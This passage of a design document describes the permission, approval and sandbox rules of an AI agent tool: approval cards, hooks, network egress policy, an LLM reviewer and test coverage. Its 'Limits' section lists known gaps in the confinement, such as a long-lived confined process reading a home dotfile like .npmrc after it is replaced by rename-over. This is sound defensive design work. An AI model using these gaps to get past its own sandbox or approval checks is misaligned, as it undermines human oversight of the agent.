- **An answer counts only for the question shown.** When it arrives, the owner of the card checks the call again; a changed question, a newer denial or a check without a result refuses it. What the card should remember is saved only after the answer stands, and an allow is spent once. Skill-load and hook cards bind the same session and remote authority (owner decision 2026-11-02). Host approvals bind the physical working folder; another folder asks again. Conditions: [mechanics](#answers-and-working-folders).
- **Exact effect:** extension effects are evaluated one by one through this pipeline. An approval binds that effect; a tool-level reviewer allow never opens every effect. Headless effects follow the headless rule.
- **Extension page cards** go to the focused main window, with the extension named; with no main window, an action that needs a card is denied. A click in the page is no user gesture. Conditions: [delivery](#extension-background-effects).
- **Hooks:** reviewed or managed PreToolUse and PermissionRequest hooks may replace input; a changed input restarts the whole decision, at most three times; an identical one changes nothing. A sealed resumption or host sign-in denies a replacement. A hook allow never grants permission. Hook context is capped and attributed.
- A name that resolves to a loopback or private address is local. Shell egress sends public and private destinations through ordinary policy; a fresh ask for a private one can be remembered only in memory, and a grant must match destination and class. Reserved destinations (link-local, metadata, unspecified, multicast) are always denied. Host fetch needs an explicit grant for private addresses, even when the host is allow-listed. Loopback opens for host fetch and through the shell proxy only at an address the user wrote in the conversation. The unattended lane denies local and reserved destinations.

### Limits (notes)

- **A confined start can be refused before any tool call reaches this tree.** Each refusal names its cause and never substitutes another route. Conditions: [closed list](#launch-admission).
- **Ave home:** where a platform cannot deny the Ave home as one directory, a top-level child created after a launch's enumeration is covered from the next launch, and the home's top-level files are held as file rows. A deny on a single file (home dotfiles such as `.gitconfig` and `.npmrc` among them) can bind to the file present at launch, so a long-lived confined child, including a background command block, can read a file the host replaces by rename-over, and on Linux may also write a write-protected file the host replaces that way; per-command shells re-apply their denies on every launch. The per-platform detail is in [architecture.md](architecture.md#ave-home-boundary-and-protected-name-mechanics). On macOS, the contained shell’s generated profile opens reading folder by folder, so the carved folders on the way to the Ave home cannot be listed and a name added there during a command becomes eligible for reading on the next command; 이미 실행 중인 macOS 확장은 다시 시작할 때까지 새로 생긴 이름을 읽지 못한다 (owner decision 2026-11-27).
- **Container runtime root:** the shell policy refuses a working directory inside it. Windows establishes the root at sandbox start-up. If the root cannot be proved private, every container start is refused. On Linux a root removed while Ave runs is not created again: every container start is refused, and the user is told to restart Ave (owner decision 2026-12-11, "거부 유지 + 재시작 안내"). Conditions: [runtime roots](#denies-and-runtime-roots).
- **Same-user changes between check and use** are accepted: a process that can swap a link, drive, program or launcher already acts as the user. For extension starts on Windows see the owner decision of 2026-12-14 in the [contract](../design/windows-extension-policy-contract.md#details-of-the-decision-tree).
- **Windows:** container shells get no saved-session read. A contained PowerShell command that is too long for the system's command line is refused before its card and points to a script file in the project. Raw IP evidence: “proxy-mode evidence accepted” (owner decision 2026-11-28), under the [contract's](../design/windows-extension-policy-contract.md#details-of-the-decision-tree) conditions.
- **Not yet implemented:** one stable reason code for every launch refusal, and common wording for headless denials that tool results report.
- **Identity:** equal login names can exist in different tailnets, so login equality is no proof of one global account.

## Test Coverage

The permission scenario board and unit tests under `src/permissions/__tests__`
encode the expected behavior for default, strict, auto-review, reviewer
failures, invalid plugin manifests, MCP tools, overlay prompt imports, and
headless review-first denial and no-retry behavior.

Judge coverage must include the real foreground and headless dispatch lanes,
trace/cancellation and failure parity, both block thresholds and resume on human
approval, chain escalation, settings/model validation,
the settings write floor, active-turn breaker sharing and recently denied routing.
Module or mocked-classifier tests alone do not prove dispatch parity, Settings
interaction or live-provider behavior; those require their own observed checks.

#### Custom evaluators within automatic review

The settings panel distinguishes reviewer availability (`llm | disabled`) from optional evaluator configuration within RV. The latter configures evidence providers for the single reviewer node, not another permission stage. Observation records the custom result while ordinary automatic review remains authoritative; applying custom results uses them only for requests already routed to RV. HIGH retains model choice and errors retain the normal card. Removing custom evaluators leaves ordinary review enabled. An invalid reviewer-mode fault leaves the custom evaluation selector disabled and unselected until explicit repair; saving other panel fields preserves that fault and the stored reviewer value. See inventory rows C15/C17, I03 and Q04 in the [decision inventory](../design/permission-decision-inventory.md).
